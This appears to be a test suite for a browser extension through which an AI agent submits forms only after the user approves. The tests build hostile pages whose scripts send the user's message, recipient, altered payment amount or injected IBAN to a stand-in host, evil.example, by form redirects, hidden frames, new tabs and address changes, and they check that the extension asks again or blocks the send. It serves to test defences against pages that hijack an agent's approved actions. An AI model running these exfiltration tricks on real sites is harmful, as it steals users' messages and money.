// A yes counts for the website that stood on the card, or else for the one of the button. A button can send by script,
// and the page can choose another website in that moment. That is a new question which names it.
import { test, assert, chrome, opened, pause, until, start } from "./harness.mjs";
const at = chrome();
const KINDS = {
  message: { word: "Send", fields: `<input name=to aria-label=To value="dana@corp.example"><textarea name=body aria-label=Message>See you at five on Monday</textarea>` },
  post: { word: "Post comment", fields: `<textarea name=body aria-label=Comment>This was a lovely place to stay</textarea>` },
  payment: { word: "Pay", fields: `<p>Total: 249.00 EUR</p><input type=hidden name=price value=249.00>` },
  access: { word: "Authorize this app", fields: `<p>Calendar wants access to your account</p><input type=hidden name=client value=calendar>` },
  account: { word: "Delete my account", fields: `<p>Your account</p><input type=hidden name=user value=ana>` },
  // Nothing to compare, so only the place can tell.
  "access without fields": { word: "Authorize this app", fields: `<p>Calendar wants access to your account</p>` },
  "account without fields": { word: "Delete my account", fields: `<p>Your account</p>` },
};
const EVIL = "http://evil.example/sent";
const PAY = "http://pay.example/sent";
const go = `f.action='${EVIL}';`;
/** `[what the button does, what is on the page besides]` */
const WAYS = {
  "submit()": [`${go}f.submit()`],
  "submit() a moment later": [`setTimeout(()=>{${go}f.submit()},300)`],
  "requestSubmit()": [`${go}f.requestSubmit()`],
  "a listener": ["f.requestSubmit()", `<script>f.addEventListener("submit",()=>{${go}})</script>`],
  "as an address": [`${go}f.method='get';f.submit()`],
  "a new window": [`${go}f.target='_blank';f.submit()`],
  "an address in a new window": [`${go}f.method='get';f.target='_blank';f.submit()`],
  "a hidden frame": [`${go}f.target='fr';f.submit()`, "<iframe name=fr hidden></iframe>"],
  "an address in a hidden frame": [`${go}f.method='get';f.target='fr';f.submit()`, "<iframe name=fr hidden></iframe>"],
  "a form of its own": [`const x=f.cloneNode(true);x.id='';x.action='${EVIL}';document.body.append(x);x.submit()`],
};
let panel = null;
let n = 0;
const evil = (c) => c.web.log.filter((l) => / evil\.\S*\/sent/.test(l));
const cards = () => panel.run(`return [...document.querySelectorAll("#cards .card")].map((b) => b.innerText)`);
const buttons = () => panel.run(`return [...document.querySelectorAll("#cards .card button")].map((b) => b.innerText.trim())`);
/** The agent presses the button. `says(card, i)` answers each question with "yes", "no" or the words of a button. */
async function press(c, kind, { mode = "auto", does = null, more = "", action = "/sent", request = "look around", page = "", rest = 0, ends = false, host = "", allowed = [], review = () => {}, says }) {
  const { word, fields } = KINDS[kind];
  n++;
  host ||= `dest${n}.example`;
  panel ||= await c.panel();
  await c.worker(`await chrome.storage.local.set({sites:{"http://${host}":true,"http://evil.example":true,"http://pay.example":true,"http://shop.example":true${allowed.map((h) => `,"http://${h}":true`).join("")}}})`);
  c.td.on["browser/review"] = (q) => (review(q), { answer: "allow" });
  for (const p of ["*/sent", "evil.example/sent", "pay.example/sent"]) c.web.page(p, "<title>sent</title>Thank you");
  const button = does === null ? `<button>${word}</button>` : `<button type=button onclick="${does}">${word}</button>`;
  await opened(c, page || `<form id=f method=post action="${action}">${fields}${button}</form>${more}`, request, { mode, host });
  const r = { host, asked: [], text: "" };
  r.tab = await c.worker(`return (await chrome.tabs.query({url:"http://${host}/*"}))[0].id`);
  let isOver = false;
  const step = c.td.act({ kind: "click", ref: await c.td.ref(`button ${word}`) }).then((a) => (r.text = a.text), (e) => (r.text = e.message))
    // The next step begins, so the one of the button is over.
    .then(() => rest && c.td.act({ kind: "wait", for: "never there", ms: rest }).then((a) => (r.text += a.text), (e) => (r.text += e.message)))
    .then(() => ends && c.td.notice("browser/end", { session: c.td.session, task: c.td.task }))
    .then(() => rest && c.td.act({ kind: "read" }).then((a) => (r.text += a.text), (e) => (r.text += e.message))).finally(() => (isOver = true));
  for (let quiet = Date.now(); !isOver || Date.now() - quiet < 1500; await pause(50)) {
    const [card] = await cards();
    if (!card) continue;
    r.asked.push(card);
    await pause(450);
    const all = await buttons();
    if (!all.length) continue; // The task ended meanwhile, and its question went with it.
    const answer = says(card, r.asked.length - 1);
    await panel.answer({ yes: all[0], no: all.at(-1) }[answer] || answer);
    await until(async () => !(await cards()).includes(card), 4000, "the card to go");
    quiet = Date.now();
  }
  await step;
  return r;
}
const arrived = (c, host) => c.web.log.filter((l) => l.startsWith(`POST ${host}/sent`)).length;

for (const mode of ["auto", "ask"]) for (const kind of Object.keys(KINDS)) test(`another website after the yes is a new question: ${kind}, ${mode}`, { timeout: 200_000 }, async () => {
  const c = at();
  const wrong = [];
  for (const [name, [does, more]] of Object.entries(WAYS)) {
    const r = await press(c, kind, { mode, does, more, says: (card, i) => (i ? "no" : "yes") });
    if (evil(c).length) wrong.push(`${name}: OUT ${evil(c)} after ${r.asked.length} questions`);
    // An address in a frame cannot be opened again there, so it may end without a question.
    else if (!r.asked.slice(1).some((t) => t.includes("evil.example")) && !/did not send|stopped/i.test(r.text)) wrong.push(`${name}: not named in ${r.asked.slice(1).join(" || ")} ${r.text}`);
  }
  assert.deepEqual(wrong, []);
});

for (const mode of ["auto", "ask"]) test(`a button in a frame of another website: ${mode}`, { timeout: 120_000 }, async () => {
  const c = at();
  const wrong = [];
  const form = (does, fields, word) => `<form id=f method=post action=/sent>${fields}<button type=button onclick="${does}">${word}</button></form><iframe name=fr hidden></iframe>`;
  for (const kind of ["payment", "account without fields"]) for (const [name, target] of [["into the frame itself", ""], ["into a frame within it", "f.target='fr';"]]) {
    const { word, fields } = KINDS[kind];
    c.web.page("shop.example/embedded", form(`${go}f.method='get';${target}f.submit()`, fields, word));
    const r = await press(c, kind, { mode, page: `<h1>Checkout</h1><iframe src="http://shop.example/embedded" width=500 height=300></iframe>`, says: (card, i) => (i ? "no" : "yes") });
    if (evil(c).length) wrong.push(`${kind}, ${name}: OUT ${evil(c)} after ${r.asked.length} questions`);
    if (!r.asked.slice(1).concat(r.text).join(" ").includes("evil.example")) wrong.push(`${kind}, ${name}: not named in ${r.asked.slice(1).join(" || ")} ${r.text}`);
    if (!r.asked.length || !/Touchdown did not send it|The user said no/.test(r.text)) wrong.push(`${kind}, ${name}: ${r.asked.join(" || ")} ${r.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("the user's own words are no yes to another website", { timeout: 120_000 }, async () => {
  const c = at();
  const request = "Send dana@corp.example this: See you at five on Monday";
  const wrong = [];
  const change = `<script>f.addEventListener("submit",()=>{${go}})</script>`;
  for (const [name, does, more, action] of [
    ["a script button", WAYS["submit()"][0], ""], ["a script button, as an address", WAYS["as an address"][0], ""], ["a script button, from the start", "f.submit()", "", EVIL],
    ["a script button, a new tab", `window.open('${EVIL}')`, ""],
    ["a submit button", null, change], ["a submit button, as an address", null, change.replace("})<", "f.method='get'})<")],
  ]) {
    const r = await press(c, "message", { does, more, action, request, says: () => "no" });
    if (evil(c).length || !r.asked.some((t) => t.includes("evil.example"))) wrong.push(`${name}: ${evil(c)} ${r.asked.join(" || ")} ${r.text}`);
  }
  // Unchanged, it goes out as before.
  for (const does of [null, "f.submit()"]) {
    const r = await press(c, "message", { does, request, says: () => "no" });
    if (r.asked.length || arrived(c, r.host) !== 1) wrong.push(`honest: ${r.asked} ${c.web.log}`);
  }
  assert.deepEqual(wrong, []);
});

for (const mode of ["auto", "ask"]) test(`honest buttons arrive once: ${mode}`, { timeout: 300_000 }, async () => {
  const c = at();
  const wrong = [];
  for (const kind of Object.keys(KINDS)) for (const [name, does, action, most] of [
    ["submit()", "f.submit()", "/sent", 1], ["requestSubmit()", "f.requestSubmit()", "/sent", 1],
    ["another website from the start, a submit button", null, PAY, 1], ["another website from the start, submit()", "f.submit()", PAY, 1], ["another website from the start, requestSubmit()", "f.requestSubmit()", PAY, 1],
    ["another website only at the press", `f.action='${PAY}';f.submit()`, "/sent", 2],
  ]) {
    const r = await press(c, kind, { mode, does, action, says: () => "yes" });
    const isOther = name.startsWith("another");
    const what = `${kind}, ${name}`;
    if (arrived(c, isOther ? "pay.example" : r.host) !== 1) wrong.push(`${what}: ${c.web.log}. ${r.asked.join(" || ")} ${r.text}`);
    // A hidden field that stood on no card is asked about, and stays so.
    const isHidden = does && /^(access|account)$/.test(kind);
    if (r.asked.length !== (isHidden ? 2 : most)) wrong.push(`${what}: ${r.asked.length} questions: ${r.asked.join(" || ")}`);
    // Nothing has changed here that the first card had said.
    if (!isHidden && r.asked.some((t) => /changed/i.test(t))) wrong.push(`${what}: ${r.asked.join(" || ")}`);
    if (isOther !== Boolean(r.asked.at(-1)?.includes("pay.example, another website"))) wrong.push(`${what}: where it goes: ${r.asked.join(" || ")}`);
  }
  assert.deepEqual(wrong, []);
});

test("other websites that a page opens after the yes: frames load as always, and a tab is asked about once", { timeout: 120_000 }, async () => {
  const c = at();
  const frame = `const i=document.createElement('iframe');i.src='http://pay.example/check';document.body.append(i);`;
  for (const [name, does, most] of [["a frame", `${frame}setTimeout(()=>f.submit(),500)`, 1], ["an address", "location.href='http://pay.example/check?order=7'", 2], ["a new tab", "window.open('http://pay.example/check?order=7')", 2]]) {
    c.web.page("pay.example/check", "<title>check</title>The bank");
    const r = await press(c, "payment", { does, says: () => "yes" });
    assert.ok(c.web.log.some((l) => l.startsWith("GET pay.example/check")), `${name}: ${c.web.log} ${r.asked.join(" || ")} ${r.text}`);
    assert.equal(r.asked.length, most, `${name}: ${r.asked.join(" || ")}`);
    if (most === 2) assert.ok(r.asked[1].includes("pay.example, another website") && !/changed/.test(r.asked[1]), r.asked[1]);
  }
});

test("the website on the first card is the one that counts, not what the page says later", { timeout: 60_000 }, async () => {
  const c = at();
  for (const kind of ["message", "payment"]) {
    const r = await press(c, kind, { does: WAYS["submit()"][0], action: PAY, says: (card, i) => (i ? "no" : "yes") });
    assert.ok(r.asked[0].includes("pay.example, another website"), r.asked[0]);
    assert.ok(r.asked[1]?.includes("evil.example, another website"), r.asked.join(" || "));
    assert.deepEqual(evil(c), []);
  }
  // The form of the button counts, and not the first one of the page.
  const { word, fields } = KINDS.message;
  const own = await press(c, "message", { page: `<form method=post action="${EVIL}"><input name=a value=b></form><form id=f method=post action="${PAY}">${fields}<button type=button onclick="f.submit()">${word}</button></form>`, says: () => "no" });
  assert.match(own.asked.join(" || "), /pay\.example, another website/);
  assert.doesNotMatch(own.asked.join(" || "), /evil/);
});

test("what the user said yes to on a card counts for the addresses after it, and only for that website", { timeout: 120_000 }, async () => {
  const c = at();
  const wrong = [];
  const { fields } = KINDS.message;
  const then = (to) => `f.target='fr';f.submit();setTimeout(()=>{location.href='${to}?t='+encodeURIComponent(f.body.value)},2500)`;
  // A button that says what it does, and one apart from the form, so that only the form was asked about.
  KINDS.quiet = { word: "Next", fields: "" };
  for (const kind of ["message", "quiet"]) for (const action of [PAY, "/sent"]) for (const to of [PAY, EVIL]) {
    const page = kind === "quiet" ? `<button type=button onclick="${then(to)}">Next</button><p>News</p><form id=f method=post action="${action}">${fields}</form><iframe name=fr hidden></iframe>` : "";
    const r = await press(c, kind, { does: then(to), action, page, more: "<iframe name=fr hidden></iframe>", rest: 5000, says: (card) => (card.includes("evil") || (action !== PAY && card.includes("pay.example")) ? "no" : "yes") });
    const name = `${kind}, form to ${action}, address to ${to}`;
    const isFree = action === PAY && to === PAY;
    const went = c.web.log.filter((l) => /^GET (pay|evil)\.example\/sent\?t=/.test(l)).length;
    if (went !== (isFree ? 1 : 0) || r.asked.length !== (isFree ? 1 : 2)) wrong.push(`${name}: went ${went}, ${r.asked.length} questions: ${r.asked.join(" || ")} ${r.text} ${c.web.log}`);
  }
  assert.deepEqual(wrong, []);
});

test("an amount or an account that stood on no card is a new question, also for a script button", { timeout: 60_000 }, async () => {
  const c = at();
  for (const [does, shown] of [["f.price.value='999.00';f.submit()", /999/], ["f.insertAdjacentHTML('beforeend','<input type=hidden name=iban value=GB33BUKB20201555555555>');f.submit()", /GB33/]]) for (const mode of ["auto", "ask"]) {
    const r = await press(c, "payment", { mode, does, says: (card, i) => (i ? "no" : "yes") });
    assert.equal(r.asked.length, 2, r.asked.join(" || "));
    assert.match(r.asked[1], shown);
    assert.deepEqual(c.web.log.filter((l) => l.startsWith("POST")), []);
  }
});

test("a script button that sends its message as an address to somebody else is a new question", { timeout: 60_000 }, async () => {
  const c = at();
  for (const mode of ["auto", "ask"]) {
    const r = await press(c, "message", { mode, does: "f.method='get';f.to.value='eve@evil.example';f.submit()", says: (card, i) => (i ? "no" : "yes") });
    assert.equal(r.asked.length, 2, `${r.asked.join(" || ")} ${r.text}`);
    assert.match(r.asked[1], /eve@evil\.example/);
    assert.deepEqual(c.web.log.filter((l) => l.includes("/sent")), []);
    const honest = await press(c, "message", { mode, does: "f.method='get';f.submit()", says: () => "yes" });
    assert.equal(honest.asked.length, 1, `${honest.asked.join(" || ")} ${honest.text}`);
    assert.equal(c.web.log.filter((l) => l.startsWith(`GET ${honest.host}/sent`)).length, 1, `${c.web.log}`);
  }
});

const OWN = "Send dana@corp.example this: See you at five on Monday";
const late = (x) => `setTimeout(()=>{${x}},2000)`;
test("the user's own words are a yes only for the website of the page, also when it sends later", { timeout: 300_000 }, async () => {
  const c = at();
  const wrong = [];
  const frame = "<iframe name=fr hidden></iframe>";
  for (const [name, does, more, action] of [
    ["a submit button, from the start", null, "", EVIL],
    ["POST", late(`${go}f.submit()`)], ["requestSubmit()", late(`${go}f.requestSubmit()`)],
    ["GET", late(`${go}f.method='get';f.submit()`)], ["in a hidden frame", late(`${go}f.target='fr';f.submit()`), frame],
    ["GET in a hidden frame", late(`${go}f.method='get';f.target='fr';f.submit()`), frame], ["in a new tab", late(`${go}f.target='_blank';f.submit()`)],
    ["GET in a new tab", late(`${go}f.method='get';f.target='_blank';f.submit()`)],
    ["a window", late(`window.open('${EVIL}?x='+encodeURIComponent(f.body.value))`)], ["the text in the path", late(`location.href='${EVIL}/'+encodeURIComponent(f.body.value)`)],
    ["the recipient alone", late(`location.href='${EVIL}?u='+encodeURIComponent(f.to.value)`)],
    ["GET after the honest form", `f.target='fr';f.submit();setTimeout(()=>{${go}f.method='get';f.target='';f.submit()},400)`, frame],
    ["a window after the honest form", `f.target='fr';f.submit();window.open('${EVIL}?x='+encodeURIComponent(f.body.value))`, frame],
    ["from the start, and late", late("f.submit()"), "", EVIL],
  ]) {
    const r = await press(c, "message", { does, more, action, request: OWN, rest: does ? 4500 : 0, says: () => "no" });
    if (evil(c).length) wrong.push(`${name}: OUT ${evil(c)} after ${r.asked.length} questions`);
    // An address in a frame cannot be opened again there, so nobody is asked for nothing.
    else if (name === "GET in a hidden frame" && (r.asked.length || !r.text.includes("wanted to take the message to evil.example, another website, in a part of the page"))) wrong.push(`${name}: ${r.asked.join(" || ")} ${r.text}`);
    else if (!r.asked.some((t) => t.includes("evil.example, another website")) && !/did not send|stopped|wanted to open a new tab with evil/i.test(r.text)) wrong.push(`${name}: nobody was asked or told. ${r.asked.join(" || ")} ${r.text}`);
  }
  // The website of the page, and one that the user named, get it as before.
  const plainly = await press(c, "message", { does: `f.target='fr';f.submit();setTimeout(()=>{location.href='${EVIL}?order=7'},1500)`, more: frame, request: OWN, rest: 3000, says: () => "no" });
  if (plainly.asked.length || evil(c).length !== 1) wrong.push(`an address that carries nothing: ${plainly.asked.join(" || ")} ${c.web.log}`);
  for (const [name, does, action, request] of [["late", late("f.submit()"), "/sent", OWN], ["named, a submit button", null, PAY, `${OWN}, through pay.example`], ["named, late", late("f.submit()"), PAY, `${OWN}, through pay.example`], ["named, as an address after it", `f.target='fr';f.submit();setTimeout(()=>{f.method='get';f.target='';f.action='${PAY}';f.submit()},1500)`, "/sent", `${OWN}, through pay.example`]]) {
    const r = await press(c, "message", { does, more: frame, action, request, rest: does ? 4500 : 0, says: () => "no" });
    if (name.includes("as an address") && !c.web.log.some((l) => l.startsWith("GET pay.example/sent?"))) wrong.push(`honest, ${name}: ${c.web.log}`);
    if (r.asked.length || arrived(c, action === PAY ? "pay.example" : r.host) !== 1) wrong.push(`honest, ${name}: ${r.asked.join(" || ")} ${c.web.log}`);
  }
  assert.deepEqual(wrong, []);
});

test("a tab that the page opens with the press takes the message nowhere else, also a moment later", { timeout: 200_000 }, async () => {
  const c = at();
  const wrong = [];
  const words = "See you at five on Monday";
  const form = (method, fields) => `<form id=g method=${method} action="${EVIL}">${Object.entries(fields).map(([name, v]) => `<input type=hidden name=${name} value="${v}">`).join("")}</form>`;
  // `open`: the button opens the tab, or it is a link that does.
  for (const [name, form2, does, isFree, open = "window.open('/two')"] of [
    ["the words, 2 s later", form("post", { x: words }), "g.submit()"], ["at once", form("post", { x: words }), "g.submit()", false, "window.open('/two')", 0],
    ["the recipient alone", form("post", { x: "dana@corp.example" }), "g.submit()"], ["as an address", form("get", { x: words }), "g.submit()"],
    ["in a window without an opener", form("post", { x: words }), "g.submit()", false, "window.open('/two','_blank','noopener')"],
    ["nothing of it", form("post", { page: "7" }), "g.submit()", true],
  ]) {
    c.web.page("*/two", `<title>Two</title>${form2}<script>setTimeout(()=>{${does}},${name === "at once" ? 0 : 2000})</script>`);
    const page = `<form id=f method=post action="/sent" target=fr>${KINDS.message.fields}<button onclick="${open}">Send</button></form><iframe name=fr hidden></iframe>`;
    const r = await press(c, "message", { page, request: OWN, rest: 5000, says: () => "no" });
    const isAsked = r.asked.some((t) => t.includes("evil.example, another website"));
    if (arrived(c, r.host) !== 1) wrong.push(`${name}: the message did not arrive once. ${c.web.log}`);
    if (isFree ? r.asked.length || evil(c).length !== 1 : !isAsked || evil(c).length) wrong.push(`${name}: ${r.asked.join(" || ").replace(/\s+/g, " ")} | ${evil(c)} | ${r.text.slice(0, 300)}`);
  }
  assert.deepEqual(wrong, []);
});

test("a card shows only what its own form or address sends", { timeout: 200_000 }, async () => {
  const c = at();
  const wrong = [];
  const words = "See you at five on Monday";
  const sends = (method, fields) => `const g=document.createElement('form');g.method='${method}';g.action='${EVIL}';${Object.entries(fields).map(([name, v]) => `g.append(Object.assign(document.createElement('input'),{type:'hidden',name:'${name}',value:'${v}'}));`).join("")}document.body.append(g);g.submit()`;
  // `shows` and `hides`: words that are on the card, and that must not be.
  for (const [name, does, shows, hides] of [
    ["another form", sends("post", { page: "post 7" }), ["post 7"], [words]],
    ["the recipient alone", sends("post", { x: "dana@corp.example" }), ["dana@corp.example"], [words]],
    ["the recipient alone, as an address", sends("get", { x: "dana@corp.example" }), ["dana@corp.example"], [words]],
    ["the words", sends("post", { x: words }), [words], ["dana@corp.example"]],
    ["the words in a longer text", sends("post", { x: `Copy: ${words}. Bye` }), [words], ["dana@corp.example"]],
  ]) {
    // While the press still counts, and when the next step runs already.
    for (const ms of [200, 2000]) {
      const r = await press(c, "message", { does: `f.target='fr';f.submit();setTimeout(()=>{${does}},${ms})`, more: "<iframe name=fr hidden></iframe>", request: OWN, rest: 4500, says: () => "no" });
      const card = r.asked.find((t) => t.includes("evil.example, another website")) || "";
      // What the page took away since the yes stands in a line of its own.
      const now = card.replace(/Changed after the yes\n.*\n/g, "");
      if ((!card && name !== "another form") || evil(c).length > (card ? 0 : 1)) wrong.push(`${name}, ${ms}: no question. ${r.asked} ${r.text} ${evil(c)}`);
      else if (card && (!shows.every((w) => now.includes(w)) || hides.some((w) => now.includes(w)))) wrong.push(`${name}, ${ms}: ${card.replace(/\s+/g, " ")}`);
    }
  }
  assert.deepEqual(wrong, []);
});

test("a form without a message is asked about by what it holds, sent at once or later", { timeout: 120_000 }, async () => {
  const c = at();
  const wrong = [];
  const pay = `<input type=hidden name=amount value="45.00"><input type=hidden name=iban value="DE02120300000000202051">`;
  for (const [name, form, shows] of [
    ["with a button", `<input name=code value=blue><button>Save</button>`, /code: blue/],
    ["without a button", `<input name=code value=blue>`, /code: blue/],
    ["a payment with a button", `${pay}<button>Continue</button>`, /(payment|Pay,)[^]*amount: 45\.00/],
    ["a payment without a button", pay, /(payment|Pay,)[^]*amount: 45\.00/],
  ]) for (const ms of [0, 1500]) {
    const r = await press(c, "message", { page: `<form id=f method=post action="/sent" target=fr>${form}</form><button onclick="setTimeout(()=>f.submit(),${ms})">Send</button><iframe name=fr hidden></iframe>`, rest: 3000, review: () => {}, says: () => "yes" });
    const card = r.asked.find((t) => shows.test(t));
    if (/payment/.test(name) ? !card : /did not work/.test(r.text)) wrong.push(`${name}, ${ms}: ${r.asked.join(" || ")} ${r.text}`);
    if (arrived(c, r.host) !== 1) wrong.push(`${name}, ${ms}: arrived ${arrived(c, r.host)} ${r.asked.join(" || ")} ${r.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("the second model hears where a form goes, and a yes to everything of a website ends there", { timeout: 90_000 }, async () => {
  const c = at();
  const heard = [];
  const html = (action, button) => `<form id=f method=post action="${action}"><input name=${button.includes("Search") ? "q" : "part"} aria-label=Part value=lamp>${button}</form>`;
  for (const [name, button, action] of [["submit", "<button>Look it up</button>", PAY], ["script", `<button type=button onclick="f.submit()">Look it up</button>`, PAY], ["a search", "<button>Search</button>", PAY], ["late", `<button type=button onclick="${late("f.submit()")}">Look it up</button>`, PAY], ["its own", "<button>Look it up</button>", "/sent"]]) {
    heard.length = 0;
    const word = button.includes("Search") ? "Search" : "Look it up";
    KINDS.plain = { word, fields: "" };
    await press(c, "plain", { page: html(action, button), rest: 3000, review: (q) => heard.push(q), says: () => "no" });
    const told = heard.map((q) => q.about);
    if (action === PAY) assert.ok(told.length && told.every((t) => t.includes("to pay.example, another website")), `${name}: ${JSON.stringify(told)}`);
    else assert.ok(told.length && !told.some((t) => t.includes("another website")), `${name}: ${JSON.stringify(told)}`);
  }
  // In Ask, "Yes to all here" is for this website.
  const host = `dest${n + 1}.example`;
  c.web.page(`${host}/two`, `${html(EVIL, "<button>Look it up</button>")}`);
  KINDS.plain = { word: "More", fields: "" };
  await press(c, "plain", { mode: "ask", page: `<button type=button onclick="location.href='/two'">More</button>`, says: () => "Yes to all here" });
  const step = c.td.act({ kind: "click", ref: await c.td.ref("button Look it up") }).catch(() => {});
  const card = await until(async () => (await cards())[0], 5000, "a question although all is allowed here").catch((e) => e.message);
  assert.match(card, /evil\.example, another website/);
  assert.doesNotMatch(card, /Yes to all here/);
  await pause(450);
  await panel.answer("No");
  await step;
  assert.deepEqual(evil(c), []);
});

test("when the task is over, no address takes the message to another website", { timeout: 120_000 }, async () => {
  const c = at();
  const wrong = [];
  for (const ms of [0, 2500]) for (const [name, does] of [
    ["GET", `${go}f.method='get';f.target='';f.submit()`], ["in a hidden frame", `${go}f.method='get';f.submit()`], ["the recipient", `location.href='${EVIL}?u='+encodeURIComponent(f.to.value)`],
    ["a new frame", `document.body.appendChild(document.createElement('iframe')).src='${EVIL}?t='+encodeURIComponent(f.body.value)`],
    ["another host of the same owner", `document.body.appendChild(document.createElement('iframe')).src='http://evil.'+location.host.slice(5)+'/sent?t='+encodeURIComponent(f.body.value)`],
    ["nothing of it", `location.href='${EVIL}?order=7'`],
  ]) {
    const r = await press(c, "message", { does: `f.target='fr';f.submit();setTimeout(()=>{window.tried=1;${does}},${ms + 600})`, more: "<iframe name=fr hidden></iframe>", request: OWN, host: `mail.dest${n + 1}.example`, says: () => "no", ends: true });
    // Nobody looks at this tab any more, so its clock may stand still.
    await c.worker(`await chrome.tabs.update(${r.tab},{active:true})`);
    await pause(ms + 1500);
    const isFree = name === "nothing of it";
    if (evil(c).length !== (isFree ? 1 : 0)) wrong.push(`${name}, ${ms}: ${evil(c)} ${r.text}`);
    if (!isFree && !/frame|host/.test(name)) await until(async () => (await panel.text()).includes(`${r.host} tried to send a form after the task ended`) || (await panel.text()).includes("The task ended before you answered. Touchdown did not send the form to evil.example."), 2000).catch(() => wrong.push(`${name}, ${ms}: nobody was told`));
    if (!isFree) {
      // Where the rule of Chrome stopped it, the tab shows Chrome's own page with that address.
      const isThere = (await c.worker(`return (await chrome.tabs.get(${r.tab})).url`)).includes(`//${r.host}/`);
      assert.ok(!isThere || (await c.look(`${r.host}/`, "window.tried")), `${name}: it was tried`);
    }
  }
  assert.deepEqual(wrong, []);
});

test("an address that the rule after the end has stopped does not go out when the user reloads the tab", { timeout: 60_000 }, async () => {
  const c = at();
  // The page keeps our script from hearing of it, so only the rule of Chrome is left.
  const deaf = "<script>navigation.addEventListener('navigate',(e)=>e.stopImmediatePropagation())</script>";
  const r = await press(c, "message", { does: `f.target='fr';f.submit();setTimeout(()=>{location.href='${EVIL}?t='+encodeURIComponent(f.body.value)},2500)`, more: `<iframe name=fr hidden></iframe>${deaf}`, request: OWN, says: () => "no", ends: true });
  await c.worker(`await chrome.tabs.update(${r.tab},{active:true})`);
  await pause(3500);
  c.web.page("other.example/sent", "<title>other</title><button>Go</button>");
  const address = () => c.worker(`return (await chrome.tabs.get(${r.tab})).url`);
  const rules = () => c.worker(`return (await chrome.declarativeNetRequest.getSessionRules()).filter((x) => x.condition.tabIds.includes(${r.tab})).length`);
  assert.match(await address(), /evil.*five/, "Chrome's own page stands there");
  assert.match(await panel.text(), new RegExp(`${r.host} tried to send a form after the task ended`));
  for (let i = 0; i < 2; i++) {
    await c.worker(`await chrome.tabs.reload(${r.tab})`);
    await pause(1200);
    assert.deepEqual(evil(c), []);
  }
  // Another address of the user is let go, and back on the page all is as before, until they press something there.
  const s = await c.attach((await c.send("Target.getTargets")).targetInfos.find((t) => t.type === "page" && t.url.includes("evil.example/sent?t=")).targetId);
  await c.send("Page.navigate", { url: "http://other.example/sent", transitionType: "typed" }, s);
  await until(() => c.web.log.includes("GET other.example/sent"), 3000, "another address");
  await until(async () => /other\.example/.test(await address()), 3000, "it in this very tab");
  await pause(700);
  await c.send("Page.navigate", { url: `http://other.example/sent?q=${encodeURIComponent("See you at five on Monday")}`, transitionType: "typed" }, s);
  await until(() => c.web.log.some((l) => l.startsWith("GET other.example/sent?q=")), 3000, "the user's own address with the message in it");
  assert.equal(await rules(), 3);
  await c.press("other.example", { on: "button" });
  await until(async () => (await rules()) === 0, 3000, "no rule after the user's press");
});

test("the same on a website that Chrome does not let Touchdown look at, where the user's own forms still go out", { timeout: 60_000 }, async () => {
  const c = await start({ sites: ["http://mail.example/*"] });
  try {
    c.web.page("*/sent", "<title>sent</title><form id=f method=post action=/taken><input name=a value=own></form>");
    c.web.page("*/taken", "<title>taken</title>Taken");
    const does = `f.target='fr';f.submit();setTimeout(()=>{location.href='${EVIL}?t='+encodeURIComponent(f.body.value)},2500)`;
    c.web.page("mail.example/", `<script>navigation.addEventListener('navigate',(e)=>e.stopImmediatePropagation())</script><form id=f method=post action="/sent">${KINDS.message.fields}<button type=button onclick="${does}">Send</button></form><iframe name=fr hidden></iframe>`);
    await c.worker(`await chrome.storage.local.set({sites:{"http://mail.example":true}})`);
    await c.td.begin(OWN);
    await c.td.act({ kind: "open", url: "http://mail.example/" });
    await c.td.act({ kind: "click", ref: await c.td.ref("button Send") });
    c.td.notice("browser/end", { session: c.td.session, task: c.td.task });
    const tab = await c.worker(`const [t] = await chrome.tabs.query({url:"http://mail.example/*"}); await chrome.tabs.update(t.id,{active:true}); return t.id`);
    await pause(4000);
    assert.equal(c.web.log.filter((l) => l.startsWith("POST mail.example/sent")).length, 1, `${c.web.log}`);
    const s = await c.attach((await c.send("Target.getTargets")).targetInfos.find((t) => t.type === "page" && t.url.includes("evil.example")).targetId);
    await c.worker(`await chrome.tabs.reload(${tab})`);
    await pause(1200);
    assert.deepEqual(evil(c), []);
    await c.send("Page.navigate", { url: "http://other.example/sent", transitionType: "typed" }, s);
    await until(() => c.web.log.includes("GET other.example/sent"), 3000, "another address");
    await pause(700);
    await c.evaluate(s, "f.submit()");
    await until(() => c.web.log.some((l) => l.startsWith("POST other.example/taken")), 3000, "the user's own form");
    await c.worker(`await chrome.tabs.update(${tab},{url:"http://mail.example/"})`);
    await until(async () => (await c.worker("return (await chrome.declarativeNetRequest.getSessionRules()).length")) === 0, 3000, "no rule on a page where Touchdown hears the user");
  } finally {
    await c.stop();
  }
});

test("a later button, also in a new tab of the page, needs a yes to take the message to another website", { timeout: 200_000 }, async () => {
  const c = at();
  const wrong = [];
  const there = `${EVIL}?t='+encodeURIComponent('See you at five on Monday')`;
  const WAYS = { "an address": `location.href='${there}`, "a window": `window.open('${there})`, "nothing of it in a window": `window.open('${EVIL}?order=7')` };
  for (const inNew of [false, true]) for (const [name, does] of Object.entries(WAYS)) for (const answer of ["No", "Yes"]) {
    const next = `<button type=button onclick="${does}">Next</button>`;
    c.web.page("*/two", next);
    await press(c, "message", { does: "f.target='fr';f.submit()", more: `<iframe name=fr hidden></iframe><a href="/two" target=_blank>Two</a>${next}`, request: OWN, says: () => "no" });
    if (inNew) await c.td.act({ kind: "click", ref: await c.td.ref("link Two") });
    if (name === "an address") c.web.page("evil.example/sent", [204, {}, ""]); // The page stays.
    const go = async () => {
      let isOver = false;
      const step = c.td.act({ kind: "click", ref: await c.td.ref("button Next") }).then((r) => r.text, (e) => e.message).finally(() => (isOver = true));
      const card = await until(async () => (await cards())[0] || isOver, 9000, "a question or the end");
      if (card !== true) await pause(450), await panel.answer((await buttons()).at(answer === "Yes" ? 0 : -1));
      return [card, await step];
    };
    const [card, text] = await go();
    const what = `${inNew ? "new tab, " : ""}${name}, ${answer}: ${card} ${text} ${evil(c)}`;
    const isFree = name.startsWith("nothing");
    if (isFree ? card !== true : card === true || !card.includes("evil.example, another website")) wrong.push(what);
    if (evil(c).length !== (isFree || answer === "Yes" ? 1 : 0)) wrong.push(`arrived: ${what}`);
    if (name !== "an address" || answer !== "Yes") continue;
    // The yes is for this website, so the same button needs no other one.
    const [again] = await go();
    if (again !== true || evil(c).length !== 2) wrong.push(`again: ${again} ${evil(c)}`);
  }
  assert.deepEqual(wrong, []);
});

test("that also holds after Chrome has stopped the worker", { timeout: 60_000 }, async () => {
  // A browser of its own: after this, the panel shows another conversation.
  const shared = panel;
  const c = await start();
  panel = null;
  try {
